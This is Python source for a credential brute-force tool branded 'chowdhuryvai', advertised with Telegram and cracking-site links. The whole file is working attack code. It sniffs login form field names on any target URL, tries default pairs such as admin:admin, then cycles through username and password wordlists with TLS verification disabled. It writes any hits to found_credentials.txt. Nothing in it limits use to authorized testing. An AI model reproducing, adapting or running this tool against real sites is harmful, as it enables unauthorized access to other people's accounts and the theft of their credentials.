import requests
import sys
import time
import threading
import json
import os
import re
from datetime import datetime

class ChowdhuryVaiBruteForce:
    def __init__(self):
        self.version = "v5.0"
        self.author = "chowdhuryvai"
        self.requests_made = 0
        self.success_count = 0
        self.failed_count = 0
        self.is_running = False
        self.found_credentials = []
        self.session = requests.Session()
        
        # Contact Information
        self.telegram_id = "https://t.me/darkvaiadmin"
        self.telegram_channel = "https://t.me/windowspremiumkey"
        self.website = "https://crackyworld.com/"
        
        # Colors for terminal
        self.colors = {
            'RED': '\033[91m',
            'GREEN': '\033[92m',
            'YELLOW': '\033[93m',
            'BLUE': '\033[94m',
            'PURPLE': '\033[95m',
            'CYAN': '\033[96m',
            'WHITE': '\033[97m',
            'BOLD': '\033[1m',
            'UNDERLINE': '\033[4m',
            'END': '\033[0m'
        }

    def print_banner(self):
        banner = f"""
{self.colors['PURPLE']}{self.colors['BOLD']}
   ██████ ██   ██  ██████  ██     ██ ██   ██ ██████  ██    ██ ██    ██  █████  ██ 
  ██      ██   ██ ██    ██ ██     ██ ██   ██ ██   ██ ██    ██ ██    ██ ██   ██ ██ 
  ██      ███████ ██    ██ ██  █  ██ ███████ ██   ██ ██    ██ ██    ██ ███████ ██ 
  ██      ██   ██ ██    ██ ██ ███ ██ ██   ██ ██   ██ ██    ██ ██    ██ ██   ██ ██ 
   ██████ ██   ██  ██████   ███ ███  ██   ██ ██████   ██████   ██████  ██   ██ ██ 
{self.colors['END']}
{self.colors['CYAN']}{self.colors['BOLD']}                    Advanced Login Panel Brute Force Tool {self.version}{self.colors['END']}
{self.colors['YELLOW']}                        Created by: {self.author}{self.colors['END']}
{self.colors['GREEN']}              Telegram: {self.telegram_id}{self.colors['END']}
{self.colors['BLUE']}              Channel: {self.telegram_channel}{self.colors['END']}
{self.colors['RED']}              Website: {self.website}{self.colors['END']}
{self.colors['PURPLE']}────────────────────────────────────────────────────────────────────────────{self.colors['END']}
"""
        print(banner)

    def print_status(self, message, color='WHITE'):
        timestamp = datetime.now().strftime("%H:%M:%S")
        print(f"{self.colors[color]}[{timestamp}] {message}{self.colors['END']}")

    def clear_screen(self):
        os.system('cls' if os.name == 'nt' else 'clear')

    def load_wordlist(self, filename):
        try:
            with open(filename, 'r', encoding='utf-8', errors='ignore') as file:
                words = [line.strip() for line in file if line.strip()]
                self.print_status(f"Successfully loaded {len(words)} items from {filename}", 'GREEN')
                return words
        except FileNotFoundError:
            self.print_status(f"Error: Wordlist file '{filename}' not found!", 'RED')
            return []
        except Exception as e:
            self.print_status(f"Error loading wordlist: {str(e)}", 'RED')
            return []

    def parse_headers(self, headers_string):
        try:
            if headers_string.startswith('{'):
                return json.loads(headers_string)
            else:
                headers = {}
                for header in headers_string.split(','):
                    if ':' in header:
                        key, value = header.split(':', 1)
                        headers[key.strip()] = value.strip()
                return headers
        except Exception as e:
            self.print_status(f"Error parsing headers: {str(e)}", 'RED')
            return None

    def smart_detect_login_form(self, target_url):
        """Advanced login form detection with multiple strategies"""
        self.print_status("Smart detecting login form...", 'CYAN')
        
        try:
            response = self.session.get(target_url, timeout=10)
            content = response.text.lower()
            
            # Strategy 1: Common field name patterns
            field_patterns = {
                'username': ['username', 'user', 'email', 'login', 'userid', 'user_name', 'uname', 'usr'],
                'password': ['password', 'pass', 'pwd', 'passwd', 'pswd'],
                'submit': ['submit', 'login', 'signin', 'btnlogin', 'button']
            }
            
            detected_fields = {'username_field': 'username', 'password_field': 'password'}
            
            # Find most common username field
            for field_type, patterns in field_patterns.items():
                for pattern in patterns:
                    if field_type == 'username':
                        # Check in input fields
                        input_pattern = f'name=[\'"]?({pattern})[\'"]?'
                        if re.search(input_pattern, content):
                            detected_fields['username_field'] = pattern
                            break
                        # Check in placeholder or label
                        if pattern in content:
                            detected_fields['username_field'] = pattern
                            break
            
            # Find most common password field
            for pattern in field_patterns['password']:
                input_pattern = f'name=[\'"]?({pattern})[\'"]?'
                if re.search(input_pattern, content):
                    detected_fields['password_field'] = pattern
                    break
                if pattern in content:
                    detected_fields['password_field'] = pattern
                    break
            
            self.print_status(f"Detected fields: {detected_fields}", 'GREEN')
            return detected_fields
            
        except Exception as e:
            self.print_status(f"Smart detection failed: {str(e)}", 'YELLOW')
            return {'username_field': 'username', 'password_field': 'password'}

    def test_with_known_credentials(self, target_url, method, data_pattern, headers, login_fields):
        """Test with common credentials to verify detection works"""
        self.print_status("Testing with known credentials...", 'CYAN')
        
        test_credentials = [
            ('admin', 'admin'),
            ('admin', 'password'),
            ('test', 'test'),
            ('demo', 'demo')
        ]
        
        for username, password in test_credentials:
            success, response = self.perform_login_request(target_url, username, password, method, data_pattern, headers, login_fields)
            if success:
                self.print_status(f"✓ Detection works! Test credentials {username}:{password} detected as SUCCESS", 'GREEN')
                return True
            else:
                self.print_status(f"✗ Test {username}:{password} failed - may need configuration adjustment", 'YELLOW')
        
        self.print_status("⚠️  All test credentials failed - please check configuration manually", 'RED')
        return False

    def perform_login_request(self, target_url, username, password, method, data_pattern, headers, login_fields):
        """Perform the actual login request with proper session handling"""
        try:
            # Default headers if not provided
            if not headers:
                headers = {
                    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
                    'Content-Type': 'application/x-www-form-urlencoded',
                    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
                    'Accept-Language': 'en-US,en;q=0.9',
                    'Accept-Encoding': 'gzip, deflate, br',
                    'Connection': 'keep-alive',
                    'Referer': target_url,
                    'Origin': target_url.split('/')[0] + '//' + target_url.split('/')[2],
                    'Upgrade-Insecure-Requests': '1'
                }
            
            # Build login data
            if data_pattern:
                login_data = data_pattern.replace('{username}', str(username)).replace('{password}', str(password))
            else:
                username_field = login_fields.get('username_field', 'username')
                password_field = login_fields.get('password_field', 'password')
                login_data = f'{username_field}={username}&{password_field}={password}'
            
            # Convert data string to dict for better handling
            data_dict = {}
            for item in login_data.split('&'):
                if '=' in item:
                    key, value = item.split('=', 1)
                    data_dict[key] = value
            
            # Perform login request
            if method.upper() == 'POST':
                response = self.session.post(
                    target_url, 
                    data=data_dict, 
                    headers=headers, 
                    timeout=15, 
                    allow_redirects=True,
                    verify=False
                )
            else:
                response = self.session.get(
                    target_url, 
                    params=data_dict, 
                    headers=headers, 
                    timeout=15, 
                    allow_redirects=True,
                    verify=False
                )
            
            return self.analyze_login_success(response), response
            
        except Exception as e:
            self.print_status(f"Login request failed: {str(e)}", 'RED')
            return False, None

    def analyze_login_success(self, response):
        """Advanced analysis to determine if login was successful"""
        if response is None:
            return False
        
        content = response.text.lower()
        current_url = response.url.lower()
        
        # STRONG SUCCESS INDICATORS (high confidence)
        strong_success_indicators = [
            'logout', 'log out', 'sign out', 'my account', 'dashboard', 
            'welcome', 'admin panel', 'control panel', 'main menu',
            'profile', 'account settings', 'user panel', 'successful login',
            'you are logged in', 'login successful'
        ]
        
        # STRONG FAILURE INDICATORS (high confidence)
        strong_failure_indicators = [
            'invalid username', 'invalid password', 'wrong username', 
            'wrong password', 'incorrect credentials', 'login failed',
            'access denied', 'authentication failed', 'invalid login',
            'username and password do not match', 'no account found'
        ]
        
        # Check URL changes (redirect often indicates success)
        if 'login' not in current_url and 'signin' not in current_url:
            if 'admin' in current_url or 'dashboard' in current_url or 'profile' in current_url:
                return True
        
        # Check for strong success indicators
        success_count = sum(1 for indicator in strong_success_indicators if indicator in content)
        if success_count >= 1:  # Even one strong success indicator is good
            return True
        
        # Check for strong failure indicators
        failure_count = sum(1 for indicator in strong_failure_indicators if indicator in content)
        if failure_count >= 1:
            return False
        
        # Check status code and content length
        if response.status_code in [200, 301, 302]:
            # If redirected to different page (not login page)
            if response.history and len(response.history) > 0:
                if any('login' not in r.url.lower() for r in response.history):
                    return True
            
            # Check for login form elements (indicates failure)
            login_form_elements = ['<input type="password"', 'name="password"', 'login form', 'sign in']
            login_elements_count = sum(1 for element in login_form_elements if element in content)
            
            # If no login form elements found, likely success
            if login_elements_count == 0:
                return True
        
        return False

    def brute_force_attack(self, target_url, usernames, passwords, method='POST', data_pattern=None, 
                          success_indicator=None, headers=None, delay=0, login_fields=None):
        self.is_running = True
        self.requests_made = 0
        self.success_count = 0
        self.failed_count = 0
        self.found_credentials = []
        
        # Reset session for new attack
        self.session = requests.Session()
        
        self.print_status(f"Starting brute force attack on: {target_url}", 'CYAN')
        self.print_status(f"Total usernames: {len(usernames)}, Total passwords: {len(passwords)}", 'YELLOW')
        self.print_status(f"Total combinations: {len(usernames) * len(passwords)}", 'YELLOW')
        self.print_status(f"Method: {method}, Delay: {delay}s", 'BLUE')
        
        # Test detection first
        self.test_with_known_credentials(target_url, method, data_pattern, headers, login_fields)
        
        self.print_status("Attack in progress...", 'GREEN')
        print()
        
        start_time = time.time()
        combination_count = 0
        total_combinations = len(usernames) * len(passwords)
        
        try:
            for username in usernames:
                if not self.is_running:
                    break
                    
                for password in passwords:
                    if not self.is_running:
                        break
                    
                    combination_count += 1
                    progress = (combination_count / total_combinations) * 100
                    
                    self.print_status(f"Progress: {progress:.1f}% | Trying: {username} : {password}", 'WHITE')
                    
                    success, response = self.perform_login_request(target_url, username, password, method, data_pattern, headers, login_fields)
                    
                    if success:
                        self.success_count += 1
                        self.found_credentials.append((username, password))
                        self.print_status(f"🎯 SUCCESS! Found valid credentials: {username} : {password}", 'GREEN')
                        # Save to file immediately
                        with open('found_credentials.txt', 'a', encoding='utf-8') as f:
                            f.write(f"{username}:{password} | URL: {target_url} | Time: {datetime.now()}\n")
                        
                        # Optional: Stop after first success
                        stop_after_success = input(f"{self.colors['YELLOW']}Stop after this success? (y/n): {self.colors['END']}").strip().lower()
                        if stop_after_success == 'y':
                            self.is_running = False
                            break
                    else:
                        self.failed_count += 1
                    
                    if delay > 0:
                        time.sleep(delay)
        
        except KeyboardInterrupt:
            self.print_status("Attack interrupted by user", 'YELLOW')
        except Exception as e:
            self.print_status(f"Attack error: {str(e)}", 'RED')
        
        end_time = time.time()
        elapsed_time = end_time - start_time
        
        print()
        self.print_status("="*50, 'PURPLE')
        self.print_status(f"ATTACK COMPLETED!", 'CYAN')
        self.print_status(f"Time elapsed: {elapsed_time:.2f} seconds", 'YELLOW')
        self.print_status(f"Total requests: {self.requests_made}", 'YELLOW')
        self.print_status(f"Successful logins: {self.success_count}", 'GREEN')
        self.print_status(f"Failed attempts: {self.failed_count}", 'RED')
        self.print_status(f"Success rate: {(self.success_count/max(1, self.requests_made))*100:.2f}%", 'BLUE')
        
        if self.found_credentials:
            self.print_status("🎉 FOUND CREDENTIALS:", 'GREEN')
            for i, (username, password) in enumerate(self.found_credentials, 1):
                self.print_status(f"  {i}. {username} : {password}", 'GREEN')
            self.print_status("Credentials saved to 'found_credentials.txt'", 'GREEN')
        else:
            self.print_status("No valid credentials found", 'YELLOW')
            self.print_status("Tip: Try manual configuration with test credentials", 'BLUE')
        
        self.print_status("="*50, 'PURPLE')

    def manual_configuration_mode(self):
        """Manual configuration for problematic sites"""
        self.clear_screen()
        self.print_banner()
        
        self.print_status("MANUAL CONFIGURATION MODE", 'CYAN')
        self.print_status("Use this mode if automatic detection fails", 'YELLOW')
        print()
        
        target_url = input(f"{self.colors['YELLOW']}Target URL: {self.colors['END']}").strip()
        
        # Manual field configuration
        print(f"\n{self.colors['CYAN']}Manual Field Configuration:{self.colors['END']}")
        username_field = input(f"{self.colors['YELLOW']}Username field name [username]: {self.colors['END']}").strip() or 'username'
        password_field = input(f"{self.colors['YELLOW']}Password field name [password]: {self.colors['END']}").strip() or 'password'
        
        login_fields = {'username_field': username_field, 'password_field': password_field}
        
        # Test with manual credentials
        print(f"\n{self.colors['CYAN']}Test Configuration:{self.colors['END']}")
        test_user = input(f"{self.colors['YELLOW']}Test username: {self.colors['END']}").strip()
        test_pass = input(f"{self.colors['YELLOW']}Test password: {self.colors['END']}").strip()
        
        if test_user and test_pass:
            self.print_status("Testing manual configuration...", 'CYAN')
            success, response = self.perform_login_request(target_url, test_user, test_pass, 'POST', None, None, login_fields)
            
            if success:
                self.print_status("✓ MANUAL CONFIGURATION SUCCESSFUL!", 'GREEN')
                self.print_status("The tool will now work with real credentials", 'GREEN')
                return target_url, login_fields
            else:
                self.print_status("✗ Manual configuration failed", 'RED')
                self.print_status("Response analysis:", 'YELLOW')
                if response:
                    self.print_status(f"Status: {response.status_code}", 'WHITE')
                    self.print_status(f"URL: {response.url}", 'WHITE')
                return None, None
        
        return target_url, login_fields

    def interactive_mode(self):
        self.clear_screen()
        self.print_banner()
        
        self.print_status("Interactive Mode Started", 'CYAN')
        print()
        
        # Choose mode
        print(f"{self.colors['CYAN']}Select Mode:{self.colors['END']}")
        print(f"{self.colors['GREEN']}[1]{self.colors['END']} Automatic Detection (Recommended)")
        print(f"{self.colors['GREEN']}[2]{self.colors['END']} Manual Configuration (If automatic fails)")
        
        mode = input(f"{self.colors['YELLOW']}Choose mode [1]: {self.colors['END']}").strip() or '1'
        
        if mode == '2':
            target_url, login_fields = self.manual_configuration_mode()
            if not target_url:
                return
        else:
            # Automatic mode
            target_url = input(f"{self.colors['YELLOW']}Enter target URL: {self.colors['END']}").strip()
            login_fields = self.smart_detect_login_form(target_url)
        
        # Get credentials
        usernames = []
        username_input = input(f"{self.colors['YELLOW']}Enter username or username file: {self.colors['END']}").strip()
        if username_input:
            if os.path.isfile(username_input):
                usernames = self.load_wordlist(username_input)
            else:
                usernames = [username_input]
        
        passwords = []
        password_input = input(f"{self.colors['YELLOW']}Enter password or password file: {self.colors['END']}").strip()
        if password_input:
            if os.path.isfile(password_input):
                passwords = self.load_wordlist(password_input)
            else:
                passwords = [password_input]
        
        if not usernames or not passwords:
            self.print_status("No valid credentials provided", 'RED')
            return
        
        # Start attack
        self.brute_force_attack(target_url, usernames, passwords, 'POST', None, None, None, 0, login_fields)

def main():
    tool = ChowdhuryVaiBruteForce()
    
    if len(sys.argv) == 1:
        tool.interactive_mode()
    else:
        tool.print_banner()
        tool.print_status("Use interactive mode for better accuracy: python script.py", 'YELLOW')
        tool.interactive_mode()

if __name__ == "__main__":
    main()
